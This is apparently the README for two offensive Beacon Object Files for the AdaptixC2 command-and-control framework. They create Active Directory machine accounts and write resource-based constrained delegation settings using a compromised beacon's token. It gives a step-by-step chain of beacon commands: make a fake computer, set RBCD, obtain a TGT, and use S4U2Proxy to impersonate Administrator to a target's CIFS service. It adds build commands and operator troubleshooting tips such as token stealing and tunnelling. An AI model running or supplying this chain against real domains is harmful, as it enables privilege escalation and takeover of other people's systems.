# add-computer + add-rbcd

Two BOFs for [AdaptixC2](https://github.com/AdaptixC2/AdaptixC2) / LDAP-BOF that create machine accounts and configure Resource-Based Constrained Delegation (RBCD) using the current beacon token — no explicit credentials required.

Both use the same SASL sign+seal bind pattern from `set-password-auth`.

---

## add-computer

Creates a machine account in AD with a password, SPNs, and dnsHostName set correctly.

### Usage

```
ldap add-computer <name> -p <password> [-ou <ou>] -dc <dc_fqdn> [--ldaps]
```

| Argument | Required | Description |
|---|---|---|
| `name` | Yes | Computer name (trailing `$` optional — stripped automatically) |
| `-p` | Yes | Password — must be quoted with single quotes in shell to preserve special chars |
| `-ou` | No | Target OU (default: `CN=Computers,DC=...`) |
| `-dc` | Yes | DC FQDN — hostname not IP |
| `--ldaps` | No | Use LDAPS 636 (falls back to 389 SASL sign+seal) |

### Example

```
beacon > ldap add-computer FAKE$ -p 'FakePass123!' -dc dc01.domain.local
```

### Password quoting note

The BOF receives the password as a raw string. Shell quoting matters:

```
-p P@ssw0rd!        # shell may interpret ! — use single quotes
-p 'P@ssw0rd!'      # correct — single quotes prevent expansion
```

If the password itself contains single quotes (e.g. `'P@ssw0rd!'` with literal quotes), use double quotes around the whole credential in impacket-style tools, or use the BOF which handles the raw string directly.

### What it creates

- `objectClass`: computer
- `sAMAccountName`: `NAME$`
- `dNSHostName`: `name.domain.local`
- `servicePrincipalName`: `HOST/name`, `HOST/name.domain.local`, `RestrictedKrbHost/name`, `RestrictedKrbHost/name.domain.local`
- `userAccountControl`: 4096 (enabled) or 4098 (disabled with `--disabled`)
- `unicodePwd`: UTF-16LE encoded with surrounding double quotes per `unicodePwd` spec

---

## add-rbcd

Writes `msDS-AllowedToActOnBehalfOfOtherIdentity` on a target object to allow a principal to impersonate any user to it via S4U2Proxy.

### Usage

```
ldap add-rbcd <target> <principal> [-ou <ou>] -dc <dc_fqdn> [--ldaps]
```

| Argument | Required | Description |
|---|---|---|
| `target` | Yes | Object to configure RBCD on (sAMAccountName or DN) |
| `principal` | Yes | Account allowed to delegate (sAMAccountName or DN) |
| `-ou` | No | Search base for name resolution |
| `-dc` | Yes | DC FQDN |
| `--ldaps` | No | Use LDAPS 636 |

### Example — full RBCD chain

```
# 1. Create fake machine account
beacon > ldap add-computer FAKE$ -p 'FakePass123!' -dc dc01.domain.local

# 2. Set RBCD — allow FAKE$ to impersonate to TARGET
beacon > ldap add-rbcd TARGET$ FAKE$ -dc dc01.domain.local

# 3. Get TGT for FAKE$
beacon > kerbeus asktgt /user:FAKE$ /password:'FakePass123!' /aes

# 4. S4U2Proxy — get service ticket as Administrator
beacon > kerbeus s4u /impersonateuser:Administrator \
           /msdsspn:cifs/TARGET.domain.local \
           /ptt /dc:<DC_IP> \
           /ticket:<FAKE$_TGT_base64>
```

### Critical implementation note — SDDL access mask

The RBCD security descriptor must use the **fully expanded** access mask `0xF01FF`, not the SDDL shortcut `GA` (GENERIC_ALL = `0x10000000`).

**Why this matters:**

When the KDC evaluates S4U2Proxy, it reads the ACE mask from `msDS-AllowedToActOnBehalfOfOtherIdentity` directly as stored. It does **not** perform generic-to-specific rights expansion (the `GENERIC_MAPPING` table expansion). So:

| SDDL used | Stored mask | KDC sees | S4U2Proxy result |
|---|---|---|---|
| `(A;;GA;;;SID)` | `0x10000000` | Unknown specific rights | `KDC_ERR_BADOPTION` |
| `(A;;0xF01FF;;;SID)` | `0x000F01FF` | Full AD object rights | Success |

Both forms write successfully to AD, both read back with the correct SID, and both pass LDAP validation — the failure is silent and only manifests at the KDC during S4U2Proxy. This is why operators can spend hours debugging an "incorrect" S4U chain when the BOF reported `[+] RBCD written successfully`.

`0xF01FF` is the expanded form of GENERIC_ALL for AD objects:

```
0x000001FF  ADS rights (create/delete child, list, self, read/write prop, delete tree, list object, control access)
0x000F0000  Standard rights (DELETE, READ_CONTROL, WRITE_DAC, WRITE_OWNER)
```

This matches what impacket's `rbcd.py` hardcodes as `983551` (`0x000F01FF`).

---

## Build

```bash
mkdir -p _bin/LDAP

# add-computer
x86_64-w64-mingw32-gcc \
  -I _include -I src/common \
  -Os -masm=intel -fno-stack-protector -mno-stack-arg-probe \
  -DBOF -c src/add/add-computer.c \
  -o _bin/LDAP/add-computer.x64.o
x86_64-w64-mingw32-strip --strip-unneeded _bin/LDAP/add-computer.x64.o

# add-rbcd
x86_64-w64-mingw32-gcc \
  -I _include -I src/common \
  -Os -masm=intel -fno-stack-protector -mno-stack-arg-probe \
  -DBOF -c src/add/add-rbcd.c \
  -o _bin/LDAP/add-rbcd.x64.o
x86_64-w64-mingw32-strip --strip-unneeded _bin/LDAP/add-rbcd.x64.o
```

Or via Makefile:

```bash
make
```

---

## Common errors

| Error | Cause | Fix |
|---|---|---|
| `Bind failed (0x51)` | No TGT in beacon token | `steal_token <pid>` from interactive process |
| `ldap_add_s failed (0x44)` | Computer already exists | Use different name |
| `ldap_add_s failed (0x32)` | MAQ hit or no Create Child permission | Check `ms-DS-MachineAccountQuota`, use DA token |
| `ldap_add_s failed (0x13)` | Password policy / LDAP channel not sealed | Channel encryption required for `unicodePwd` |
| `RBCD written but S4U2Proxy fails` | Old BOF used `GA` mask — silent bug | Recompile with fixed `add-rbcd.c` using `0xF01FF` |
| `KDC_ERR_BADOPTION` from kerbeus | Wrong access mask in RBCD SD | See above |
| `KRB_AP_ERR_BAD_INTEGRITY` from impacket getST | Getting TGT from RODC (not main DC) | Use main DC IP for `-dc-ip` |
| `STATUS_MORE_PROCESSING_REQUIRED` on SMB | SOCKS proxy breaking Kerberos multi-connection handshake | Use chisel tunnel instead of SOCKS |

---

## Notes

- `add-rbcd` uses `LDAP_MOD_REPLACE` — it overwrites any existing RBCD configuration. Use `get-rbcd` to read before writing if you need to preserve existing entries.
- For RODC targets: write RBCD via the main DC (`-dc dc01.domain.local`), but request the S4U2Proxy ticket via the RODC's KDC IP (`-dc-ip <RODC_IP>` in impacket getST). The RODC's own KDC issues the ticket; the main DC handles the LDAP write.
- The `add-computer` BOF requires LDAPS or SASL sign+seal for `unicodePwd` — plain LDAP 389 without encryption will return success from `ldap_add_s` but the DC discards the password silently.
